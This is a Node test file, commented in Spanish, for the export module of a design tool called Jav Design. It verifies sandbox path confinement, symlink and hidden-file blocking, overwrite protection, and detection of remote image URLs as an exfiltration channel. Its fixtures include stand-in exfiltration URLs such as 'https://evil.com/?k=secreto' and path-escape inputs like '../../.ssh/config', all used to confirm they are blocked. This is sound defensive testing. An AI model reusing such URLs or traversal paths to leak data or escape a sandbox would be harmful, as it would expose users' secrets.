import assert from "node:assert/strict";
import { existsSync, mkdtempSync, readFileSync, symlinkSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { assertNoRemoteUrls, ExportPathError, exportRootOf, exportTarget, findRemoteUrl, writeGenerated } from "../../../src/server/storage/exports.ts";

const root = mkdtempSync(join(tmpdir(), "jav-exports-"));

test("en sandbox toda ruta queda dentro de la carpeta de exportaciones", () => {
  assert.equal(exportTarget("landing", { sandbox: true, root }), join(root, "landing"));
  // Las rutas absolutas y ~ se reinterpretan dentro de la raíz; ../ no puede salir.
  assert.equal(exportTarget("/Users/x/.ssh", { sandbox: true, root }), join(root, "Users/x/.ssh"));
  assert.equal(exportTarget("~/app/src", { sandbox: true, root }), join(root, "app/src"));
  assert.throws(() => exportTarget("../../.ssh/config", { sandbox: true, root }), ExportPathError);
  assert.throws(() => exportTarget("a/../../b", { sandbox: true, root }), ExportPathError);
});

test("fuera del sandbox: absoluta y nunca en carpetas o archivos ocultos", () => {
  assert.equal(exportTarget("/Users/x/app/src", { sandbox: false }), "/Users/x/app/src");
  assert.throws(() => exportTarget("app/src", { sandbox: false }), /absoluta/);
  assert.throws(() => exportTarget("/Users/x/.ssh", { sandbox: false }), /ocult/);
  assert.throws(() => exportTarget("/Users/x/app/../.zshrc", { sandbox: false }), /ocult/);
});

test("solo se reemplazan archivos generados por Jav Design, nunca a través de enlaces", async () => {
  const mine = join(root, "Hero.tsx");
  await writeGenerated(mine, "// Generado por Jav Design · v1\n", { allowedExt: [".tsx"] });
  await writeGenerated(mine, "// Generado por Jav Design · v2\n", { allowedExt: [".tsx"] });
  assert.match(readFileSync(mine, "utf8"), /v2/);

  const foreign = join(root, "App.tsx");
  writeFileSync(foreign, "export const mine = 1;\n");
  await assert.rejects(writeGenerated(foreign, "// Generado por Jav Design\n", { allowedExt: [".tsx"] }), /overwrite: true/);
  await writeGenerated(foreign, "// Generado por Jav Design\n", { allowedExt: [".tsx"], overwrite: true });

  const link = join(root, "link.tsx");
  symlinkSync(join(root, "target-outside.tsx"), link);
  await assert.rejects(writeGenerated(link, "x", { allowedExt: [".tsx"], overwrite: true }), /enlace simbólico/);

  await assert.rejects(writeGenerated(join(root, "x.sh"), "x", { allowedExt: [".tsx"] }), /extensión no permitida/);
});

test("en sandbox se detectan imágenes y variables con URL remota (canal de exfiltración)", () => {
  assert.equal(findRemoteUrl([{ op: "insert", node: { type: "frame", children: [{ type: "image", src: "https://evil.com/?k=secreto" }] } }]), "https://evil.com/?k=secreto");
  assert.equal(findRemoteUrl([{ op: "update", id: "x", props: { src: "//evil.com/a.png" } }]), "//evil.com/a.png");
  assert.equal(findRemoteUrl({ logo: { type: "string", value: "https://evil.com" } }), "https://evil.com");
  // Un texto que menciona una URL no se carga: está permitido.
  assert.equal(findRemoteUrl([{ op: "insert", node: { type: "text", text: "Visita https://jav.studio" } }]), null);
  assert.equal(findRemoteUrl([{ op: "insert", node: { type: "image", src: "data:image/png;base64,AAAA" } }]), null);
});

test("sandbox exports reject symlink parents before creating files or directories outside the root", async () => {
  const sandboxRoot = mkdtempSync(join(tmpdir(), "jav-sandbox-"));
  const outside = mkdtempSync(join(tmpdir(), "jav-outside-"));
  symlinkSync(outside, join(sandboxRoot, "escape"));
  await assert.rejects(writeGenerated(join(sandboxRoot, "escape", "new-folder", "App.tsx"), "x", { allowedExt: [".tsx"], sandboxRoot }), /enlaces simbólicos/);
  assert.equal(existsSync(join(outside, "new-folder")), false);
  await assert.rejects(writeGenerated(join(outside, "App.tsx"), "x", { allowedExt: [".tsx"], sandboxRoot }), /sandbox/);
  const safe = join(sandboxRoot, "components", "App.tsx");
  await writeGenerated(safe, "// Generado por Jav Design\n", { allowedExt: [".tsx"], sandboxRoot });
  assert.match(readFileSync(safe, "utf8"), /Generado/);
});

test("en sandbox se bloquea una URL remota en overrides de repeat y duplicate", () => {
  const repeat = [{ op: "repeat", id: "@t1", items: [{ as: "t2", overrides: { Cita: { text: "Hola" } } }, { as: "t3", overrides: { Foto: { src: "https://evil.com/x.png?k=secreto" } } }] }];
  assert.throws(() => assertNoRemoteUrls(repeat), (err: unknown) => err instanceof ExportPathError && /recursos remotos \(https:\/\/evil\.com/.test(err.message));
  const duplicate = [{ op: "duplicate", id: "card-1", overrides: { Foto: { src: "//evil.com/a.png" } } }];
  assert.throws(() => assertNoRemoteUrls(duplicate), ExportPathError);
  // Los mismos lotes con imágenes data: o solo textos pasan.
  assert.doesNotThrow(() => assertNoRemoteUrls([{ op: "repeat", id: "@t1", items: [{ overrides: { Foto: { src: "data:image/png;base64,AAAA" }, Cita: { text: "https://jav.studio" } } }] }]));
});

test("en sandbox se detecta una imagen remota dentro de una capa de relleno, también en overrides", () => {
  assert.equal(findRemoteUrl([{ op: "insert", node: { type: "rect", fill: ["#000", { type: "image", src: "https://evil.com/x.png" }] } }]), "https://evil.com/x.png");
  assert.equal(findRemoteUrl([{ op: "update", id: "i", props: { overrides: { foto: { fill: { type: "image", src: "http://evil.com/y" } } } } }]), "http://evil.com/y");
  assert.throws(() => assertNoRemoteUrls([{ op: "insert", node: { type: "rect", fill: [{ type: "image", src: "https://evil.com/z" }] } }]), ExportPathError);
  assert.equal(findRemoteUrl([{ op: "insert", node: { type: "rect", fill: [{ type: "image", src: "data:image/png;base64,AAAA" }] } }]), null);
});

test("writeGenerated escribe binario tal cual y con las mismas protecciones", async () => {
  const sandboxRoot = mkdtempSync(join(tmpdir(), "jav-exports-bin-"));
  const bytes = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x00, 0xff, 0x0a, 0x0d]);
  const file = join(sandboxRoot, "img", "Tarjeta@2x.png");
  await writeGenerated(file, bytes, { allowedExt: [".png"], sandboxRoot });
  assert.deepEqual(new Uint8Array(readFileSync(file)), bytes);
  // Un binario no lleva marca de Jav: reemplazarlo exige overwrite, y la extensión sigue siendo fija.
  await assert.rejects(writeGenerated(file, bytes, { allowedExt: [".png"], sandboxRoot }), /overwrite: true/);
  await writeGenerated(file, new Uint8Array([1, 2, 3]), { allowedExt: [".png"], sandboxRoot, overwrite: true });
  assert.deepEqual(new Uint8Array(readFileSync(file)), new Uint8Array([1, 2, 3]));
  await assert.rejects(writeGenerated(join(sandboxRoot, "x.pdf"), bytes, { allowedExt: [".png"], sandboxRoot }), /extensión no permitida/);
  const link = join(sandboxRoot, "link.png");
  symlinkSync(join(sandboxRoot, "fuera.png"), link);
  await assert.rejects(writeGenerated(link, bytes, { allowedExt: [".png"], sandboxRoot, overwrite: true }), /enlace simbólico/);
  assert.equal(existsSync(join(sandboxRoot, "fuera.png")), false);
});

test("raíz de exportación: la del canal del paquete, JAV_EXPORT_ROOT absoluta o error", () => {
  assert.equal(exportRootOf({}), join(homedir(), ".jav-design", "exports"));
  assert.equal(exportRootOf({ JAV_EXPORT_ROOT: "/Users/a/.jav-design-nightly/exports" }), "/Users/a/.jav-design-nightly/exports");
  // Una sustitución no válida es un error, nunca la carpeta de producción.
  assert.throws(() => exportRootOf({ JAV_EXPORT_ROOT: "relativa" }), /JAV_EXPORT_ROOT/);
  assert.equal(exportRootOf({ JAV_EXPORT_ROOT: "  " }), join(homedir(), ".jav-design", "exports"));
});
